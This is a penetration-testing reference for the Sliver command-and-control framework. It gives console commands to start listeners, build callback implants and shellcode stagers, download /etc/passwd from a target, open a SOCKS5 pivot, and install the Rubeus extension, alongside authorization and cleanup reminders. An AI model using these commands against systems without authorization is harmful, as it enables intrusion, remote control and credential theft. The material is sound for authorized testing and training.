# Introduction

+ Sliver is an open-source command-and-control (C2) framework from BishopFox.
+ It makes implants for Windows, Linux, and macOS. Each implant connects out to a server that you control.
+ Sliver has two parts:
  - `sliver-server` — the server. It starts the listeners, builds the implants, and keeps the data.
  - `sliver-client` — the operator console. It sends tasks to the server.
+ An implant runs in one of two modes:
  - **Session** — an interactive channel. Each command runs immediately.
  - **Beacon** — a timed check-in. The implant asks the server for tasks at intervals.
+ The implant uses mTLS, WireGuard, HTTP(S), or DNS to connect. mTLS and WireGuard are the recommended transports.
+ Use Sliver only on systems that you own, or that you have written permission to test.

# How it works

```
   Operator host                 C2 server                     Target host
 +-----------------+          +------------------+          +------------------+
 |  sliver-client  |   gRPC   |  sliver-server   |   mTLS   |     implant      |
 |    (console)    |<========>|    (listeners)   |<========>|  session/beacon  |
 +-----------------+  :31337  +------------------+   :8888  +------------------+
                                     |
                                     | builds
                                     v
                              +--------------+
                              | implant file |
                              +--------------+
```

+ The operator starts a listener on the server. The server builds an implant that contains the listener address. The implant connects out to the server. The server shows the implant as a session or as a beacon.
+ The target starts the connection. A firewall on the target usually blocks inbound connections, but it permits outbound connections.

## Session and beacon

```
 Session   operator -- task --> implant -- result --> operator      (immediate)
 Beacon    implant -- check-in --> server -- task --> implant ...   (each interval)
```

+ A session is good for hands-on work. A beacon is good for long operations, because it makes less traffic.
+ Use `reconfig` to change the interval of a live beacon.

# Commands

1. **Start the server:**
```bash
$ sliver-server
```
+ The first start unpacks the server files into `~/.sliver/`.

2. **Enable multiplayer and make an operator file (optional):**
```
[server] sliver > multiplayer
[server] sliver > new-operator --name alice --lhost 10.10.14.62 --permissions all
```
+ The server writes a `.cfg` file. Give this file to the operator. The operator imports it and connects:
```bash
$ sliver-client import alice_10.10.14.62.cfg
$ sliver-client
```
+ The multiplayer listener uses TCP/31337 by default.

3. **Start an mTLS listener:**
```
[server] sliver > mtls --lport 8888
[server] sliver > jobs
```
+ `jobs` shows the ID, the protocol, and the port of each listener.

4. **Build a session implant:**
```
[server] sliver > generate --mtls 10.10.14.62 --os windows --arch amd64 --save /tmp
```
+ Give at least one endpoint with `--mtls`, `--wg`, `--http`, or `--dns`.

5. **Build a beacon implant:**
```
[server] sliver > generate beacon --mtls 10.10.14.62 --os linux --seconds 60 --jitter 30
```
+ `--seconds 60` sets a 60-second check-in. `--jitter 30` adds a random delay of up to 30 percent.

6. **Show the implants and select one:**
```
[server] sliver > implants
[server] sliver > sessions
[server] sliver > beacons
[server] sliver > use <implant-id>
```

7. **Run tasks in a session:**
```
[sliver] (SESSION) > info
[sliver] (SESSION) > whoami
[sliver] (SESSION) > ls
[sliver] (SESSION) > download /etc/passwd
[sliver] (SESSION) > socks5 start
```
+ `socks5 start` opens a SOCKS5 proxy. Use this proxy with proxychains to reach the internal network.

8. **Save the build options as a profile (for shellcode and stagers):**
```
[server] sliver > profiles new --mtls 10.10.14.62 --format shellcode win-shellcode
[server] sliver > stage-listener --url 10.10.14.62:1234 --profile win-shellcode
```

9. **Install an extension from the armory:**
```
[server] sliver > armory
[server] sliver > armory install rubeus
[server] sliver > armory update
```

10. **Stop a listener:**
```
[server] sliver > jobs -k <job-id>
```

## Options

+ `--mtls <host:port>` — mutual TLS endpoint. The default port is 8888.
+ `--wg <host:port>` — WireGuard endpoint.
+ `--http <host>` — HTTP or HTTPS endpoint.
+ `--dns <domain>` — DNS endpoint.
+ `--os <os>` and `--arch <arch>` — the target platform, for example `windows` and `amd64`.
+ `--save <dir>` — the output directory for the implant file.
+ `--seconds <n>` and `--jitter <n>` — the beacon interval and the random delay in percent.
+ `--format <type>` — the output type: `exe`, `shared`, `shellcode`, or `service`.
+ `reconfig --seconds <n>` — change the interval of a live beacon.
+ `jobs -k <id>` — stop a listener job.

## Notes

+ Sliver is not in the Kali or Arch core repositories. Get the release archive from `github.com/BishopFox/sliver/releases`. The project also supplies an install script on `sliver.sh`. Read the script before you run it.
+ The default ports are 8888 for mTLS and 31337 for multiplayer. Change them if the network filters these ports.
+ The implant must contain an address that the target can reach. Do not put a private address in an implant for an internet target.
+ Keep the server behind a firewall rule that permits only the implant ports.
+ An implant without a limit runs until you remove it. Use `--limit-datetime` to stop the implant at a set time.
+ Remove each implant and each listener when the test ends.
